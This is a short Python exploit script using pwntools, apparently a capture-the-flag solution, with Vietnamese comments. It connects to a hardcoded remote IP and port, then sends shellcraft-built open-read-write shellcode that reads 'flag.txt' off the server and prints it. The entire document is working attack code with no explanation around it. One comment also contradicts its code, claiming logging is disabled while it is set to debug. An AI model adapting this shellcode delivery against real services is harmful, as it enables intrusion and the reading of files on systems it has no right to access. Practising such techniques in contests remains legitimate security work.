from pwn import *

context.log_level = 'debug'  # Tắt log để chỉ in kết quả cuối cùng

# Cấu hình kiến trúc 64-bit
context.arch = 'amd64'

# Kết nối đến server
host = '34.62.69.250'
port = 41053
r = remote(host, port)

# Đợi server in ra chuỗi yêu cầu nhập
r.recvuntil(b'stage:')

# Xây dựng shellcode ORW tự động bằng shellcraft
# 1. Mở file "flag.txt"
sc = shellcraft.open('flag.txt', 0)
# 2. Đọc vào Stack (rsp) từ File Descriptor vừa mở (được lưu trong rax)
sc += shellcraft.read('rax', 'rsp', 0x100)
# 3. Ghi nội dung từ Stack ra stdout (fd = 1)
sc += shellcraft.write(1, 'rsp', 0x100)
# 4. Thoát gọn gàng
sc += shellcraft.exit(0)

# Biên dịch shellcode sang mã máy (bytes)
payload = asm(sc)

r.send(payload)

output = r.recvall()
print(output.decode('utf-8', 'ignore'))